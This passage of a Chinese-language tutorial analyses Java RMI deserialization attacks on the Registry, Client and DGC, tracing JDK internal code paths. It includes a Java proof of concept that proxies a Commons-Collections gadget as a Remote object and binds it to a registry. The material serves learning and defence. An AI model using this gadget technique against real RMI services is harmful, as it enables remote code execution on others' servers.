但是也有条件，并不是说默认开启的。1.Server 端必须加载和配置好 SecurityManager，2.`java.rmi.server.useCodebaseOnly=false`必须开启 3.版本必须是 6u45/7u21 之前
具体的代码，我们还是从服务端的 UnicastServerRef 的 dispatch 看
依然还是反序列化参数的过程，我们进到默认的参数反序列化方法

![image.png](./images/66.webp)

这里的参数 var1 是我们指定的方法名，var2 则是 MarshalInputStream

![image.png](./images/67.webp)

当我们继续跟进 unmarshalValue 的时候，他调用的是 `MarshalInputStream`

![image.png](./images/68.webp)

待会反序列化的时候会调用 resolveClass 方法

![image.png](./images/69.webp)

这里的逻辑：首先调用 readLocation ，获取到 Codebase 的地址，然后获取到我们想要反序列化的类名，之后检测一下`useCodebaseOnly`是否开启
然后就开始调用 `RMIClassLoader`的 loadClass 方法，跟进

![image.png](./images/70.webp)

这里的话需要一直跟进到`sun.rmi.server.LoaderHandler`的 loadClassForName

![image.png](./images/71.webp)

通过 Class.forName 来实现类加载，这里传入了自定的类加载器`LoaderHandler$Loader`
而这里的 Loader 也是 URLClassLoader 的子类

![image.png](./images/72.webp)

不论是 Client 端还是 Server 端，两端只要有一段配置了 `java.rmi.server.codebase` 那么 Client 就能够通过这个参数传递 Server 端不存在的类，pushServer 端去恶意 codebase 加载恶意类了

### 0x02 攻击对象为 Registry

#### 1x01 客户端攻击 Registry

先看客户端，很明显的就是直接 lookup，然后经由注册中心的 `RegistryImpl_Skel` 的 dispatch 方法中关于 lookup 的处理逻辑

![image.png](./images/73.webp)

那么这里的反序列化的啥呢？是我们 lookup 参数中传入的指定远程对象的名称

![image.png](./images/74.webp)

就比如说这里的 Hello
那我们可以将序列化数据传入 lookup 的参数，只需注意这里必须是字符串参数才能接受

#### 1x02 Server 攻击 Registry

Server 端与注册中心有很多交互的可能，bind rebind 等，回顾一下服务端对注册中心交互的流程，获取到注册中心对象，创建了 Stub 动态代理对象，给 Registry 端发送了信息，新线程开启，并且开始调入 UnicastServerRef 的 dispatch 方法，又由于此时是在注册中心端处理的逻辑，进入 olddispatch，调用 RegistryImpl_Skel 的 dispatch （可以往 2-2-0x01 复习一下流程）

![image.png](./images/75.webp)

有两处的反序列化操作，一个是绑定的键—-var7，一个是绑定的我们传入的远程对象，第一个是 String 类型，没有利用可能，只能看第二个参数的反序列化，必须继承自 Remote 接口，之后就可以直接打 CC 等
实现的话我们直接用 AnnotationInvocationHandler 来代理了 Remote 接口 即可
代码实现可以参考如下

```java
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Naming;
import java.rmi.Remote;
import java.rmi.registry.LocateRegistry;
import java.util.HashMap;
import  java.rmi.registry.*;

public class POCtest {
    public static void main(String[] args) throws Exception {
        LocateRegistry.createRegistry(1099);
        Registry registry= (Registry) LocateRegistry.getRegistry("localhost",1099);
        Class<?> c=Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor=c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);

        HashMap<String,Object> map=new HashMap<>();
        map.put("a",new EvilClass().getEvil());

        InvocationHandler invocationHandler=(InvocationHandler) constructor.newInstance(Target.class,map);
        Remote remote= (Remote)  Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{Remote.class},invocationHandler);

        Naming.bind("a",remote);
    }
}
```

这里的获取 CC6 的 hashmap 是通过new EvilClass().getEvil()实现的，与上面客户端攻击 Registry 的获取恶意对象是一样的代码，这里的处理方式不同，因为我们传入的恶意类必须是 Remote 类型 ，那就靠 AnnotationInvocationHandler 来 代理 Remote 接口满足要求
然后就是把申请完代理类之后的恶意类传入 bind 的第二个参数即可
实际上，当我们在 RegistryImpl_Skel 中查看每个方法的处理逻辑，不止 bind 方法一处直接 readObject 了，包括 bind rebind 等等方法的攻击方式都是大同小异的
**请注意：攻击 Registry 端是存在 JDK 版本限制的，这里可以去看看白日梦组长 RMI 的视频，讲的很详细**

### 0x03 攻击对象为 Client

我个人理解，常用于反制手段，因为刚才我们上面对于 Registry 端或者 Server 端都是首先考虑 Client 端发起攻击，也确实符合逻辑和实际情况，那既然三者之间的信息传输都是通过序列化和反序列化实现的，那就存在互相攻击的可能，Client 端同样
之前只提到过一点，就是客户端远程调用之后，服务端将序列化结果给传输到 Client 端的 Stub，然后进行反序列化进行结果的提取
具体调用逻辑与之前分析的相同，因为是动态代理类，直接进 Handler 的 invokeRemoteMethod 方法

![image.png](./images/76.webp)

然后进 UnicastRef 的 invoke 方法

![image.png](./images/77.webp)

将序列化数据传输给服务端经过处理后，会接受其结果，然后 UnmarShalValue 走一遍反序列化其结果
实现起来其实不太现实，一般情况要打 Client 也是将其看作 Server 端镜像着打，那么攻击方式也就是 Server 端攻击一样了

### 0x04 攻击对象为 DGC

DGC 是什么呢？中文翻译为分布式垃圾回收– Distributed Garbage Collection ，之前确实遇到过 DGCImpl 的创建过程，但是我们那个时候没有跟进流程，那他具体是用来干什么的呢？当我们 Server 端给 Client 返回一个远程对象供使用的时候，他会跟踪这个远程对象的调用，如果这个远程对象没有进一步的被调用，那么 Server 端 将会启用垃圾回收远程对象，每开启一个 RMI 服务，一定会伴随着 DGC 服务端的启动
我们看看具体的实现功能类和接口

![image.png](./images/78.webp)

首先是 `java.rmi.dgc.DGC` 接口,他只有两个方法，dirty 与 clean 方法

- 当客户端使用 Server 端的远程对象的时候，我们使用 dirty 来注册一个
- 当客户端不再使用远程对象时，就会调用 clean 来清除这个远程对象

他有两个实现类，一个是 DGCImpl，一个 DGCImpl_Stub

![image.png](./images/79.webp)

这里可能查找出来只有这两个，但其实还有一个 DGCImpl_Skel

![image.png](./images/80.webp)

它并没有继承自 DGC 这个接口，而是实现自 Skelton 接口
那 DGC 是什么时候创建的呢？
服务端在创建远程对象的时候，流程走到创建完集成类 UnicastServerRef 之后，开始调用它的 exportObject 方法，一直走到 TCPTransport 的 exportObject 方法这里

![image.png](./images/81.webp)

前面的流程就不讲了，看 try 块中的 `super.exportObject` 方法
跟进

![image.png](./images/82.webp)

上面 setExportedTransport 就不看了，跟进到 putTarget 方法

![image.png](./images/83.webp)

这里有一个 if 判断的内容，调用了 DGCImpl 的 dgclog 静态变量，之前有了解过，当调用一个类的静态变量时，他会自动完成类的实例化，我们跟进，实例化就不看了，当实例化完成时肯定会调用它的静态代码区

![image.png](./images/84.webp)

这里的创建逻辑有点像注册中心，不仅会创建动态代理的 Stub，还会 set 完 Skel，最后将代理类封装起来成为 Target 类，然后 put 进 ObjectTable 的 hash 键值对表
然后再看看具体的Skel

![image.png](./images/85.webp)

重点关注 dispatch

![image.png](./images/86.webp)

两个 case，一个是 clean，一个是 dirty，两者的作用我们上面已经提到了，我们只看关于两者是否存在可攻击点

![image.png](./images/87.webp)

![image.png](./images/88.webp)

两者其实都存在被攻击的可能
